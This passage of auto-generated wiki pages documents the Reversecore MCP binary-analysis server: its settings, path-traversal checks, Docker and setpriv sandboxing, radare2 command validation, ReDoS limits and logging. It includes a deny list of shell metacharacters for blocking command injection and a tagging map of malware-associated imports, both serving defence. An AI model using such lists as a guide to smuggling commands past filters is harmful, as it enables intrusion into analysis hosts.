* **Path Traversal Protection**: `_get_workspace_path()` resolves target filenames against the configured workspace directory, validating that paths do not escape the sandbox boundary via directory traversal (`ValidationError`) [reversecore_mcp/resources.py:183-196]().
* **Resource Decorator**: `resource_decorator()` wraps resource retrieval functions with both `@log_execution` and `@track_metrics` to ensure consistent telemetry across synchronous and asynchronous handlers [reversecore_mcp/resources.py:123-154]().
* **Sensitive API Tagging**: Maintains an extensive mapping (`_SENSITIVE_API_TAGS`) categorizing dangerous imports (such as process injection, dynamic loading, crypto routines, and anti-debugging checks) to assist automated triage [reversecore_mcp/resources.py:39-89]().

Sources: `reversecore_mcp/resources.py:1-196` [reversecore_mcp/resources.py:1-196]()

---

# Page: Configuration and Settings

# Configuration and Settings

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.env.example](.env.example)
- [docs/getting-started/configuration.md](docs/getting-started/configuration.md)
- [reversecore_mcp/core/config.py](reversecore_mcp/core/config.py)
- [reversecore_mcp/core/execution.py](reversecore_mcp/core/execution.py)
- [reversecore_mcp/tools/patch_explainer.py](reversecore_mcp/tools/patch_explainer.py)
- [reversecore_mcp/tools/report_tools.py](reversecore_mcp/tools/report_tools.py)
- [tests/unit/core/test_sandbox.py](tests/unit/core/test_sandbox.py)
- [tests/unit/core/test_tool_profiles.py](tests/unit/core/test_tool_profiles.py)

</details>



## Purpose and Scope

The configuration subsystem provides type-safe, centralized parameter management for the Reversecore MCP server. Built on top of `pydantic-settings`, it loads environment variables, validates constraints (such as range boundaries and path types), handles file size and timeout caps, and manages sandbox and transport modes. This page details the `Settings` schema, environment variable parsing rules (`REVERSECORE_*` and `MCP_*` prefixes), thread-safe singleton lifecycle management, workspace controls, and sandbox execution routing.

Sources: `reversecore_mcp/core/config.py:1-24` [], `docs/getting-started/configuration.md:1-5` []

---

## Pydantic Settings Model and Environment Parsing

The configuration core is defined by the `Settings` class inheriting from `BaseSettings` [reversecore_mcp/core/config.py:52-57] and configured via `SettingsConfigDict` [reversecore_mcp/core/config.py:59-65]. 

### Configuration Metadata and Prefixes
- **Prefix Rule**: The model uses a default environment prefix of `REVERSECORE_` case-insensitively [reversecore_mcp/core/config.py:60-64].
- **Alias Resolution**: Fields that span across different naming conventions or external specs (such as MCP protocol variables) utilize explicit `alias` parameters. For example, `api_key` maps to `MCP_API_KEY`, `host` maps to `MCP_HOST`, and `port` maps to `MCP_PORT` [reversecore_mcp/core/config.py:67-71, 163-174].
- **Dotfile Support**: Automatically discovers and loads configuration overrides from a local `.env` file in the working directory [reversecore_mcp/core/config.py:61].

### Key Settings Categories

| Category | Field Name | Environment Variable | Default Value | Description |
| :--- | :--- | :--- | :--- | :--- |
| **Workspace** | `workspace` | `REVERSECORE_WORKSPACE` | `Path.cwd` | Root folder where binaries are read/written [reversecore_mcp/core/config.py:74-77]. |
| **Workspace** | `read_dirs` | `REVERSECORE_READ_DIRS` | `""` | Comma-separated list of read-only directories [reversecore_mcp/core/config.py:78-82]. |
| **Workspace** | `strict_paths` | `REVERSECORE_STRICT_PATHS` | `false` | Raise errors if workspace paths do not exist [reversecore_mcp/core/config.py:83-88]. |
| **Transport** | `mcp_transport` | `MCP_TRANSPORT` | `stdio` | Transport mode: `stdio` or `http` [reversecore_mcp/core/config.py:191-196]. |
| **Transport** | `host` | `MCP_HOST` | `0.0.0.0` | Bind IP interface for HTTP server [reversecore_mcp/core/config.py:163-167]. |
| **Transport** | `port` | `MCP_PORT` | `8000` | Port for HTTP server binding [reversecore_mcp/core/config.py:168-174]. |
| **Security** | `api_key` | `MCP_API_KEY` | `None` | Authentication secret for HTTP endpoints [reversecore_mcp/core/config.py:67-71]. |
| **Limits** | `max_output_size` | `REVERSECORE_MAX_OUTPUT_SIZE` | `10,000,000` | Max bytes returned in tool output [reversecore_mcp/core/config.py:121-125]. |
| **Limits** | `lief_max_file_size` | `REVERSECORE_LIEF_MAX_FILE_SIZE` | `1,000,000,000` | Safety limit for LIEF binary parsing [reversecore_mcp/core/config.py:126-130]. |

Sources: `reversecore_mcp/core/config.py:52-196` [], `docs/getting-started/configuration.md:11-51` []

---

## Configuration Initialization and Lifecycle Diagram

The diagram below maps the configuration loading process from raw environment sources and `.env` files through Pydantic validation into the cached application singleton.

```mermaid
graph TD
    subgraph "Environment Space"
        EnvFile[".env File"] --> PydanticParser["BaseSettings Parser"]
        EnvVars["Environment Variables (REVERSECORE_*, MCP_*)"] --> PydanticParser
    end

    subgraph "Code Entity Space"
        PydanticParser -->|Validates & Casts| SettingsModel["Settings Class (reversecore_mcp/core/config.py:52)"]
        SettingsModel -->|Caches Singleton| ConfigSingleton["get_config() Cache"]
        ConfigSingleton -->|Provides to Subsystems| ToolExec["SandboxExecutor / Tool Modules"]
    end

    style SettingsModel fill:#f9f,stroke:#333,stroke-width:2px
    style ConfigSingleton fill:#bbf,stroke:#333,stroke-width:2px
```

Sources: `reversecore_mcp/core/config.py:1-65` [], `reversecore_mcp/core/execution.py:94-96` []

---

## Sandbox Modes and Execution Isolation

The execution subsystem uses `SandboxExecutor` to isolate potentially dangerous binary analysis commands and external tooling runs [reversecore_mcp/core/execution.py:81-185].

### Sandbox Execution Modes
- **`disabled`**: Bypasses all sandboxing wrappers, executing commands directly on the host OS [reversecore_mcp/core/execution.py:100-102].
- **`auto`**: Detects if the server is running inside an active container using `is_in_container()` [reversecore_mcp/core/execution.py:67-78]. If running inside a container, it defaults to container-level privilege dropping; if on the host, it activates host Docker isolation [reversecore_mcp/core/execution.py:104-108].
- **`host`**: Spawns an isolated `docker run` container instance with strict resource constraints (`--network none`, CPU, memory, and PID limits) and read-only volume mounts for the workspace and read-only directories [reversecore_mcp/core/execution.py:110-151].
- **`container`**: Drops privileges within an existing container environment using `setpriv` to switch user and group IDs (e.g., to `nobody`) and clear supplementary groups [reversecore_mcp/core/execution.py:153-181].

### Sandbox Decision Flow Diagram

```mermaid
graph TD
    Start["SandboxExecutor.wrap_cmd(cmd)"] --> CheckEnabled{"config.sandbox_enabled?"}
    CheckEnabled -->|False| ReturnRaw["Return Original Command"]
    CheckEnabled -->|True| CheckMode{"config.sandbox_mode?"}
    
    CheckMode -->|disabled| ReturnRaw
    CheckMode -->|auto| CheckContainer{"is_in_container()?"}
    
    CheckContainer -->|True| ModeContainer["Active Mode: container"]
    CheckContainer -->|False| ModeHost["Active Mode: host"]
    
    CheckMode -->|host| ModeHost
    CheckMode -->|container| ModeContainer
    
    ModeHost --> CheckDocker{"shutil.which('docker')"}
    CheckDocker -->|Missing| RaiseError["Raise RuntimeError (Fail Closed)"]
    CheckDocker -->|Available| BuildDocker["Build docker run Command with Volume Mounts & Limits"]
    
    ModeContainer --> CheckRoot{"os.geteuid() == 0?"}
    CheckRoot -->|False| ReturnRaw
    CheckRoot -->|True| BuildSetpriv["Wrap with setpriv reuid/regid"]

    style Start fill:#f9f,stroke:#333,stroke-width:2px
    style BuildDocker fill:#bbf,stroke:#333,stroke-width:2px
    style BuildSetpriv fill:#bbf,stroke:#333,stroke-width:2px
    style RaiseError fill:#fcc,stroke:#333,stroke-width:2px
```

Sources: `reversecore_mcp/core/execution.py:81-181` [], `tests/unit/core/test_sandbox.py:70-174` []

---

## Transport Modes and Network Bindings

The server supports multiple transport protocols configured via `MCP_TRANSPORT` [reversecore_mcp/core/config.py:45-50, 191-196]:

1. **`stdio` (Default)**: Standard input/output communication channel used for local AI desktop clients like Cursor, Claude Code, and Windsurf [docs/getting-started/configuration.md:26-26].
2. **`http`**: Server-Sent Events (SSE) based HTTP transport mode operating over a configured bind address (`MCP_HOST`) and port (`MCP_PORT`) [docs/getting-started/configuration.md:26-28].

### Security Protections in HTTP Mode
- **API Key Authentication**: When `MCP_API_KEY` is set, requests must supply the credentials via the `X-API-Key` header or `Authorization: Bearer` token [docs/getting-started/configuration.md:29-29].
- **Rate Limiting**: Controlled via `REVERSECORE_RATE_LIMIT` (default: 60 requests per minute) [docs/getting-started/configuration.md:30-30].
- **Upload Restrictions**: Bounded by `MAX_UPLOAD_SIZE` (default: 100MB) and `FILE_RETENTION_MINUTES` (default: 24 hours) [docs/getting-started/configuration.md:16-17].

Sources: `reversecore_mcp/core/config.py:45-196` [], `docs/getting-started/configuration.md:22-31` []

---

## Thread-Safe Singleton and Testing Pattern

Configuration access is managed through global getter functions that initialize and cache a thread-safe singleton instance.

- **`get_config()`**: Fetches or initializes the cached `Settings` instance.
- **`reset_config()`**: Clears the cached singleton reference, allowing unit tests to inject custom environment overrides or mock settings safely [reversecore_mcp/core/config.py:4-5].

Sources: `reversecore_mcp/core/config.py:1-6` [], `tests/unit/core/test_sandbox.py:73-84` []

---

# Page: Security Framework — Path Validation, Sandbox, and Command Spec

# Security Framework — Path Validation, Sandbox, and Command Spec

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/command_spec.py](reversecore_mcp/core/command_spec.py)
- [reversecore_mcp/core/config.py](reversecore_mcp/core/config.py)
- [reversecore_mcp/core/execution.py](reversecore_mcp/core/execution.py)
- [reversecore_mcp/core/security.py](reversecore_mcp/core/security.py)
- [reversecore_mcp/tools/radare2/r2_session.py](reversecore_mcp/tools/radare2/r2_session.py)
- [tests/unit/core/test_sandbox.py](tests/unit/core/test_sandbox.py)
- [tests/unit/core/test_tool_profiles.py](tests/unit/core/test_tool_profiles.py)
- [tests/unit/tools/radare2/test_r2_session.py](tests/unit/tools/radare2/test_r2_session.py)
- [tests/unit/tools/radare2/test_radare2_mcp_tools.py](tests/unit/tools/radare2/test_radare2_mcp_tools.py)

</details>



## Purpose and Scope
This page details the multi-layered security framework implemented across `reversecore_mcp/core/security.py`, `reversecore_mcp/core/execution.py`, `reversecore_mcp/core/command_spec.py`, and `reversecore_mcp/tools/radare2/r2_session.py`. The framework provides workspace-scoped path validation to prevent directory traversal, LRU-cached path resolution for performance, isolated subprocess execution via `SandboxExecutor`, rigorous regular-expression command specifications for radare2 tool interactions, and ReDoS (Regular Expression Denial of Service) protection for regex line filtering.

---

## 1. Workspace-Scoped Path Validation and Traversal Prevention

The security subsystem enforces strict workspace boundaries for all file and directory interactions. Path validation is mediated by `_validate_path()` and associated wrappers in `reversecore_mcp/core/security.py`, relying on an immutable `WorkspaceConfig` initialized from environment variables or settings [reversecore_mcp/core/security.py:25-63]().

When a tool receives a path parameter, validation proceeds through distinct defense stages:
1. **Type Checking & Control Character Filtering**: Validates that the input is a string and rejects control characters (`\0`, `\r`, `\n`) that could facilitate injection attacks [reversecore_mcp/core/security.py:122-133]().
2. **AI-Driven Mistake Mitigation**: If an absolute path outside the workspace is provided by an AI client (e.g., `/Users/john/Reversecore_Workspace/sample.exe`), the engine extracts the filename component and attempts to locate it within the active workspace [reversecore_mcp/core/security.py:135-151]().
3. **Workspace-Relative Resolution**: Relative paths are appended to `active_config.workspace` [reversecore_mcp/core/security.py:152-156]().
4. **Filesystem Canonicalization**: Calls `Path.resolve(strict=True)` to resolve symlinks and verify physical existence, raising a `ValidationError` if traversal escapes the root or the target does not exist [reversecore_mcp/core/security.py:158-188]().

```mermaid
graph TD
    A["Client Input Path"] --> B["_validate_path"]
    B --> C{{"Contains Control Chars?"}}
    C -- Yes --> D["Raise ValidationError"]
    C -- No --> E{{"Absolute Host Path Outside Workspace?"}}
    E -- Yes --> F["Extract Filename & Check Workspace"]
    E -- No --> G["Resolve Workspace-Relative Path"]
    F --> H["Path.resolve(strict=True)"]
    G --> H
    H --> I{{"Path Exists & Matches Expected Type?"}}
    I -- No --> D
    I -- Yes --> J["Return Canonical Path"]

    subclassDef code fill:#f9f,stroke:#333,stroke-width:2px;
    class _validate_path,ValidationError code;
```
*Sources: `reversecore_mcp/core/security.py` (lines 111–188)*

---

## 2. LRU Path Caching

To avoid costly repeated filesystem canonicalization calls during intensive binary analysis workflows, path resolution results are cached using Python's `lru_cache` decorator [reversecore_mcp/core/security.py:93-109]().

- **Cache Size**: Configured by `PATH_VALIDATION_CACHE_SIZE = 256` entries [reversecore_mcp/core/security.py:22]().
- **Cached Function**: `_resolve_path_cached(path_str: str) -> tuple[Path, bool, str]` returns a tuple of `(resolved_path, is_file, error_message)` [reversecore_mcp/core/security.py:94-101]().
- **Cache Invalidation**: `invalidate_path_cache()` and `reset_workspace_config()` clear the LRU cache when workspace configurations change or during testing fixture resets [reversecore_mcp/core/security.py:65-91]().

```mermaid
graph LR
    A["_validate_path"] --> B{{"bypass_cache == True?"}}
    B -- Yes --> C["Path.resolve(strict=True)"]
    B -- No --> D["_resolve_path_cached(path_str)"]
    D --> E["LRU Cache (Size: 256)"]
    E -- Hit --> F["Return Cached (Path, is_file, error)"]
    E -- Miss --> C
    C --> G["Store in Cache"]

    subclassDef code fill:#f9f,stroke:#333,stroke-width:2px;
    class _validate_path,_resolve_path_cached code;
```
*Sources: `reversecore_mcp/core/security.py` (lines 65–109, 158–168)*

---

## 3. Sandbox Isolation Engine (`SandboxExecutor`)

Subprocess tool execution is wrapped by `SandboxExecutor` in `reversecore_mcp/core/execution.py`. Depending on configuration flags (`sandbox_enabled`, `sandbox_mode`), commands execute either directly on the host, inside a Docker container with strict resource limits, or within a container dropping privileges via `setpriv` [reversecore_mcp/core/execution.py:81-184]().

### Sandbox Execution Modes
- **`disabled`**: Commands execute directly without wrappers [reversecore_mcp/core/execution.py:100-102]().
- **`auto`**: Evaluates `is_in_container()` to automatically select `container` mode if running inside a container, or `host` mode otherwise [reversecore_mcp/core/execution.py:104-109]().
- **`host`**: Spawns an ephemeral Docker container (`docker run --rm --network none`) with read-only workspace mounts, read-write `.cache` mounts, read-only external directories (`read_dirs`), and CPU/memory/PID limits [reversecore_mcp/core/execution.py:110-151](). Fails closed with a `RuntimeError` if Docker is unavailable [reversecore_mcp/core/execution.py:111-116]().
- **`container`**: If running as root inside a container, drops privileges to a non-root user (`sandbox_user`, e.g., `nobody`) using `setpriv` with cleared supplementary groups [reversecore_mcp/core/execution.py:153-182]().

```mermaid
graph TD
    A["SandboxExecutor.wrap_cmd(cmd)"] --> B{{"config.sandbox_enabled?"}}
    B -- False --> C["Return Original Command"]
    B -- True --> D{{"Determine active_mode (host, container, auto)"}}
    D --> E{{"active_mode == host?"}}
    E -- Yes --> F{{"Docker Available?"}}
    F -- No --> G["Raise RuntimeError (Fail Closed)"]
    F -- Yes --> H["Build Docker Run Command (--network none, -v mounts, CPU/RAM limits)"]
    E -- No --> I{{"active_mode == container?"}}
    I -- Yes --> J{{"geteuid() == 0 and setpriv available?"}}
    J -- Yes --> K["Prepend setpriv (--reuid, --regid, --clear-groups)"]
    J -- No --> C
    H --> L["Return Wrapped Command"]
    K --> L

    subclassDef code fill:#f9f,stroke:#333,stroke-width:2px;
    class SandboxExecutor,wrap_cmd,is_in_container code;
```
*Sources: `reversecore_mcp/core/execution.py` (lines 67–184)*

---

## 4. Radare2 Command Specification and Injection Defense

Radare2 interactions are secured through two layers: `CommandSpec` definitions in `reversecore_mcp/core/command_spec.py` and input validation routines in `reversecore_mcp/tools/radare2/r2_session.py` [reversecore_mcp/core/command_spec.py:1-37](), [reversecore_mcp/tools/radare2/r2_session.py:56-189]().

### Command Validation Rules
- **`CommandSpec` Regex Enforcement**: Each allowed r2 command (`pdf`, `pd`, `afl`, `px`, `iz`, `s`, etc.) possesses a compiled regular expression (`CommandSpec.regex`) ensuring that arguments adhere to expected syntax and cannot chain commands or perform shell escapes [reversecore_mcp/core/command_spec.py:22-49]().
- **Forbidden Characters & Constructs**: `_validate_r2_command()` and `_validate_identifier()` explicitly reject shell metacharacters (backticks `` ` ``, semicolons `;`, pipes `|`, ampersands `&`, redirects `>`, `<`, and dollar signs `$`) [reversecore_mcp/tools/radare2/r2_session.py:75-138]().
- **File/Script Exclusion**: The `o` (open) command is strictly barred from raw r2 command execution to prevent session backing-file switching and file path bypasses [reversecore_mcp/tools/radare2/r2_session.py:139-143]().

```mermaid
graph TD
    A["Raw r2 Command / Identifier Input"] --> B{{"_validate_r2_command / _validate_identifier"}}
    B --> C{{"Length > _MAX_RAW_R2_COMMAND_LENGTH?"}}
    C -- Yes --> D["Raise ValidationError"]
    C -- No --> E{{"Matches R2_COMMAND_SPECS Regex?"}}
    E -- No --> D
    E -- Yes --> F{{"Contains Shell Metachars (?, |, ;, &, `, $)"}}
    F -- Yes --> D
    F -- No --> G["Pass Validated Command / Identifier"]

    subclassDef code fill:#f9f,stroke:#333,stroke-width:2px;
    class CommandSpec,_validate_r2_command,_validate_identifier code;
```
*Sources: `reversecore_mcp/core/command_spec.py` (lines 22–49), `reversecore_mcp/tools/radare2/r2_session.py` (lines 75–138)*

---

## 5. ReDoS Protection and Regex Filtering

To protect against Regular Expression Denial of Service (ReDoS) vulnerabilities during output filtering and text searching, `r2_session.py` implements bounded execution strategies for regular expressions [reversecore_mcp/tools/radare2/r2_session.py:41-54]().

- **Pattern Length Caps**: Regex patterns exceeding maximum character lengths are rejected immediately [tests/unit/tools/radare2/test_radare2_mcp_tools.py:135-140]().
- **Thread Pool and Semaphore Bounds**: Regex filtering utilizes a dedicated `ThreadPoolExecutor` (`_REGEX_FILTER_EXECUTOR`) bounded by `_REGEX_FILTER_CAPACITY` semaphores (`_REGEX_FILTER_MAX_IN_FLIGHT`) to prevent resource starvation [reversecore_mcp/tools/radare2/r2_session.py:45-54]().
- **Timeouts**: Timeout bounds (`_REGEX_MATCH_MIN_TIMEOUT_SECONDS` to `_REGEX_MATCH_MAX_TIMEOUT_SECONDS`) scale dynamically based on text length to abort catastrophic backtracking [reversecore_mcp/tools/radare2/r2_session.py:41-44]().

```mermaid
graph TD
    A["Regex Filter Request"] --> B{{"Pattern Length Check"}}
    B -- Exceeds Limit --> C["Reject as Invalid/Too Long"]
    B -- Valid --> D["Acquire _REGEX_FILTER_CAPACITY Semaphore"]
    D --> E["Submit to _REGEX_FILTER_EXECUTOR ThreadPool"]
    E --> F["Execute with Timeout Scaling (_REGEX_MATCH_CHARS_PER_SECOND)"]
    F -- Timeout Exceeded --> G["Raise Timeout / Return Error Message"]
    F -- Success --> H["Return Filtered Lines"]

    subclassDef code fill:#f9f,stroke:#333,stroke-width:2px;
    class _filter_lines_by_regex,_REGEX_FILTER_EXECUTOR,_REGEX_FILTER_CAPACITY code;
```
*Sources: `reversecore_mcp/tools/radare2/r2_session.py` (lines 41–54)*

---

# Page: Subprocess Execution and Sandbox Isolation

# Subprocess Execution and Sandbox Isolation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/binary_cache.py](reversecore_mcp/core/binary_cache.py)
- [reversecore_mcp/core/config.py](reversecore_mcp/core/config.py)
- [reversecore_mcp/core/execution.py](reversecore_mcp/core/execution.py)
- [reversecore_mcp/core/resource_manager.py](reversecore_mcp/core/resource_manager.py)
- [tests/unit/core/test_config.py](tests/unit/core/test_config.py)
- [tests/unit/core/test_execution.py](tests/unit/core/test_execution.py)
- [tests/unit/core/test_json_utils.py](tests/unit/core/test_json_utils.py)
- [tests/unit/core/test_metrics.py](tests/unit/core/test_metrics.py)
- [tests/unit/core/test_plugin.py](tests/unit/core/test_plugin.py)
- [tests/unit/core/test_resilience.py](tests/unit/core/test_resilience.py)
- [tests/unit/core/test_resource_manager.py](tests/unit/core/test_resource_manager.py)
- [tests/unit/core/test_sandbox.py](tests/unit/core/test_sandbox.py)
- [tests/unit/core/test_tool_profiles.py](tests/unit/core/test_tool_profiles.py)

</details>



## Purpose and Scope

This page details the safe subprocess execution pipeline, streaming input/output handlers, output size capping, timeout handling, process tracking (`ResourceManager`), and sandbox isolation wrapping (`SandboxExecutor`) within the `reversecore_mcp/core/` package. These components ensure that binary analysis tools and external executables run securely with strict resource bounds, preventing denial of service, container breakout, and zombie process accumulation.

Sources: `[reversecore_mcp/core/execution.py:1-185]()`, `[reversecore_mcp/core/resource_manager.py:1-47]()`

---

## 1. Asynchronous Subprocess Execution (`execute_subprocess_async`)

The core execution engine is implemented in `reversecore_mcp/core/execution.py` via `execute_subprocess_async()`. It wraps asynchronous process creation (`asyncio.create_subprocess_exec`), manages process IDs (PIDs) through the `ResourceManager` subsystem, captures output streams, and enforces timeouts.

### Execution Flow and PID Lifecycle

When a tool executes a command, the command is first passed through the sandbox wrapper (`SandboxExecutor.wrap_cmd`), spawned as an asynchronous subprocess, and its PID is registered with the global `ResourceManager` for zombie reaping.

```mermaid
graph TD
        A["ToolRequest"] --> B["execute_subprocess_async"]
        B --> C["SandboxExecutor.wrap_cmd"]
        C --> D["asyncio.create_subprocess_exec"]
        D --> E["ResourceManager.track_pid"]
        E --> F["Concurrent Stream Reading stdout/stderr"]
        F --> G["ResourceManager.untrack_pid"]
        G --> H["Return (output, bytes_read)"]
```

Sources: `[reversecore_mcp/core/execution.py:1-185]()`, `[reversecore_mcp/core/resource_manager.py:39-46]()`

---

## 2. Streaming IO, Buffering, and Output Size Caps

To prevent Out-Of-Memory (OOM) errors when handling binaries or tools that produce massive outputs, `execute_subprocess_async` reads stdout and stderr concurrently in chunks (typically 8KB blocks) using asynchronous stream readers.

### Output Truncation and Limits
- **Max Output Size:** Configured via `max_output_size` in `Settings` (default: 10,000,000 bytes) `[reversecore_mcp/core/config.py:120-125]()`.
- **Truncation Behavior:** If the cumulative output exceeds `max_output_size`, the stream reader stops accumulating raw bytes into the string buffer, logs a warning, and appends a truncation notice (`[WARNING: Output truncated ...]`).
- **Concurrency:** Stdout and stderr are read concurrently to avoid pipe buffer deadlocks when subprocesses write large volumes to `stderr` (>64KB) without draining `stdout`.

Sources: `[reversecore_mcp/core/execution.py:1-185]`, `[reversecore_mcp/core/config.py:120-125]()`, `[tests/unit/core/test_execution.py:57-113]()`

---

## 3. Sandbox Isolation Engine (`SandboxExecutor`)

The `SandboxExecutor` class provides security isolation by wrapping command lists before execution `[reversecore_mcp/core/execution.py:81-185]()`. Depending on configuration settings (`sandbox_enabled`, `sandbox_mode`), it enforces isolation via Docker containers or host-level privilege dropping.

### Isolation Modes

| Mode | Behavior | Requirements / Mechanisms |
| :--- | :--- | :--- |
| **disabled** | Executes raw command without modification. | None |
| **host** | Runs command inside an isolated Docker container with zero network access and mounted workspace directories. | Docker daemon available (`shutil.which("docker")`), `--network none`, read-only workspace mount `-v workspace:workspace:ro`, resource limits (`--cpus`, `--memory`, `--pids-limit`) `[reversecore_mcp/core/execution.py:110-151]()`. |
| **container** | Drops privileges using `setpriv` when running as root inside a container. | `setpriv` utility, target user (`sandbox_user`), UID/GID switching, and group clearing (`--clear-groups`) `[reversecore_mcp/core/execution.py:153-182]()`. |
| **auto** | Automatically selects `container` if running inside a container (`is_in_container() == True`), otherwise selects `host` `[reversecore_mcp/core/execution.py:104-108]()`. | Container detection via `/.dockerenv` or `/proc/1/cgroup` inspection `[reversecore_mcp/core/execution.py:67-78]()`. |

### Sandbox Isolation Routing

```mermaid
graph TD
        S["SandboxExecutor.wrap_cmd"] --> C1{"config.sandbox_enabled"}
        C1 -- No --> R1["Return Original Cmd"]
        C1 -- Yes --> C2{"config.sandbox_mode"}
        C2 -- host --> D["Docker Container Run --network none"]
        C2 -- container --> P["setpriv --reuid/regid"]
        C2 -- auto --> D1{"is_in_container()"}
        D1 -- True --> P
        D1 -- False --> D
```

Sources: `[reversecore_mcp/core/execution.py:67-184]`, `[tests/unit/core/test_sandbox.py:70-174]()`

---

## 4. Timeout Handling and Process Lifecycle (`ResourceManager`)

Subprocess execution is strictly bounded by timeout configurations (default: 120 seconds via `default_tool_timeout` `[reversecore_mcp/core/config.py:198-203]()`).

### Timeout and Cleanup Sequence
1. **Timeout Exceeded:** If a subprocess fails to complete within the allotted `timeout` seconds, an `ExecutionTimeoutError` is raised `[reversecore_mcp/core/exceptions.py]()`.
2. **Process Termination:** The underlying process group receives termination signals (`SIGTERM`, followed by `SIGKILL` if necessary) to prevent orphaned background processes.
3. **Zombie Reaping (`ResourceManager`):** The `ResourceManager` background loop periodically invokes `_reap_zombies()`, using `os.waitpid(pid, os.WNOHANG)` to clean up defunct child processes and prevent kernel process table exhaustion `[reversecore_mcp/core/resource_manager.py:80-118]()`.

Sources: `[reversecore_mcp/core/execution.py:1-185]`, `[reversecore_mcp/core/resource_manager.py:20-118]`, `[reversecore_mcp/core/config.py:198-203]()`

---

## 5. Artifact Persistence (`workspace/outputs/`)

Analysis tools frequently generate temporary files, logs, extraction directories, and database dumps.

- **Workspace Scoping:** All file outputs are written relative to the configured `workspace` path (`[reversecore_mcp/core/config.py:73-77]()`).
- **Retention and Cleanup:** The `ResourceManager` executes periodic cleanup tasks (`cleanup()`) checking file modification times (`st_mtime`) against `file_retention_minutes` (default: 1440 minutes / 24 hours) `[reversecore_mcp/core/resource_manager.py:119-183]`, `[reversecore_mcp/core/config.py:176-181]()`. Stale temporary patterns (such as `*.tmp`, `.r2_*`, and `binwalk_extract_*`) are automatically unlinked or purged `[reversecore_mcp/core/resource_manager.py:141-176]()`.

Sources: `[reversecore_mcp/core/resource_manager.py:119-183]`, `[reversecore_mcp/core/config.py:73-77,176-181]()`

---

# Page: Instrumentation — Logging, Metrics, Decorators, and Error Handling

# Instrumentation — Logging, Metrics, Decorators, and Error Handling

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/__init__.py](reversecore_mcp/core/__init__.py)
- [reversecore_mcp/core/container.py](reversecore_mcp/core/container.py)
- [reversecore_mcp/core/decorators.py](reversecore_mcp/core/decorators.py)
- [reversecore_mcp/core/error_formatting.py](reversecore_mcp/core/error_formatting.py)
- [reversecore_mcp/core/error_handling.py](reversecore_mcp/core/error_handling.py)
- [reversecore_mcp/core/logging_config.py](reversecore_mcp/core/logging_config.py)
- [reversecore_mcp/core/metrics.py](reversecore_mcp/core/metrics.py)
- [reversecore_mcp/core/r2_helpers.py](reversecore_mcp/core/r2_helpers.py)
- [reversecore_mcp/core/r2_pool.py](reversecore_mcp/core/r2_pool.py)
- [tests/unit/core/test_container.py](tests/unit/core/test_container.py)
- [tests/unit/core/test_loader.py](tests/unit/core/test_loader.py)
- [tests/unit/core/test_r2_helpers.py](tests/unit/core/test_r2_helpers.py)
- [tests/unit/core/test_r2_pool.py](tests/unit/core/test_r2_pool.py)

</details>



## Purpose and Scope
This page documents the cross-cutting infrastructure layer in `reversecore_mcp/core/`, which provides unified observability, instrumentation, error handling, retry policies, and performance tracking across all 194 tool plugins and analytical engines. This layer ensures robust execution isolation, structured log generation, contextual telemetry tracking via asynchronous context variables, and deterministic exception mapping into standardized `ToolResult` error structures.

Sources: `[reversecore_mcp/core/__init__.py:1-78]()`, `[reversecore_mcp/core/decorators.py:1-168]()`

---

## 1. Correlation Context and Structured Logging

The logging subsystem (`reversecore_mcp/core/logging_config.py`) implements thread-safe and async-safe correlation tracking using Python's `ContextVar`. This binds requests or tool sessions to a unique correlation ID across asynchronous boundaries.

### Correlation Tracking Architecture
- `_correlation_id`: A `ContextVar[str | None]` defined at module level that stores the active correlation UUID `[reversecore_mcp/core/logging_config.py:25-25]()`.
- `get_correlation_id()`: Retrieves the current request or tool context correlation identifier `[reversecore_mcp/core/logging_config.py:28-30]()`.
- `start_correlation_context()`: Initializes a new UUIDv4 if no active correlation context exists, returning the ID and a context reset token `[reversecore_mcp/core/logging_config.py:33-41]()`.
- `reset_correlation_context()`: Restores the prior context state via token resetting upon tool completion `[reversecore_mcp/core/logging_config.py:44-46]()`.

### JSONFormatter and ContextAdapter
The `JSONFormatter` class serializes log records into structured JSON objects containing timestamps (UTC with millisecond precision), logging level, logger name, message, hostname (`platform.node()`), process/thread IDs, and tool execution metadata `[reversecore_mcp/core/logging_config.py:49-119]()`.

Custom context fields prefixed with `ctx_` are stripped of their prefix and flattened into the log entry context dictionary `[reversecore_mcp/core/logging_config.py:102-105]()`. Exception tracebacks are cleanly parsed and included under the `exception` key `[reversecore_mcp/core/logging_config.py:110-116]()`.

`ContextAdapter` subclass of `logging.LoggerAdapter` injects contextual dictionaries into individual log calls transparently `[reversecore_mcp/core/logging_config.py:121-131]()`.

```mermaid
graph TD
    subgraph "Natural Language Space: Correlation Flow"
        A["Incoming MCP Tool Invocation"] --> B["start_correlation_context()"]
        B --> C{"Active Correlation Exists?"}
        C -- "No" --> D["Generate UUIDv4 Correlation ID"]
        C -- "Yes" --> E["Inherit Existing Correlation ID"]
        D --> F["JSONFormatter.format()"]
        E --> F
        F --> G["Structured Log Output with Context"]
        G --> H["reset_correlation_context()"]
    end
    subgraph "Code Entity Space"
        B --- I["[reversecore_mcp/core/logging_config.py:33-41]()"]
        D --- J["[reversecore_mcp/core/logging_config.py:40-40]()"]
        F --- K["[reversecore_mcp/core/logging_config.py:63-119]()"]
        H --- L["[reversecore_mcp/core/logging_config.py:44-46]()"]
    end
```

Sources: `[reversecore_mcp/core/logging_config.py:25-131]()`

---

## 2. Execution Logging and Tool Decorators

The `log_execution` decorator located in `reversecore_mcp/core/decorators.py` standardizes entry/exit logging, execution time measurement, and filename extraction across tool wrappers without boilerplate repetition `[reversecore_mcp/core/decorators.py:26-42]()`.

### Argument Sniffing & Performance Logging
The decorator inspects function arguments (`file_path`, `path`, `file`) or positional arguments to extract `os.path.basename(path_str)` without instantiating heavy `pathlib.Path` objects, reducing overhead in high-throughput analysis loops `[reversecore_mcp/core/decorators.py:58-72]()`. 

It supports both synchronous and asynchronous functions using `inspect.iscoroutinefunction()` runtime detection `[reversecore_mcp/core/decorators.py:47-51]`. Execution duration in milliseconds is appended to the result object's `metadata["execution_time_ms"]` dictionary `[reversecore_mcp/core/decorators.py:84-90]()`.

```mermaid
graph TD
    subgraph "Natural Language Space: Tool Execution Lifecycle"
        T1["Tool Function Invocation"] --> T2["log_execution Decorator"]
        T2 --> T3["Extract filename via os.path.basename"]
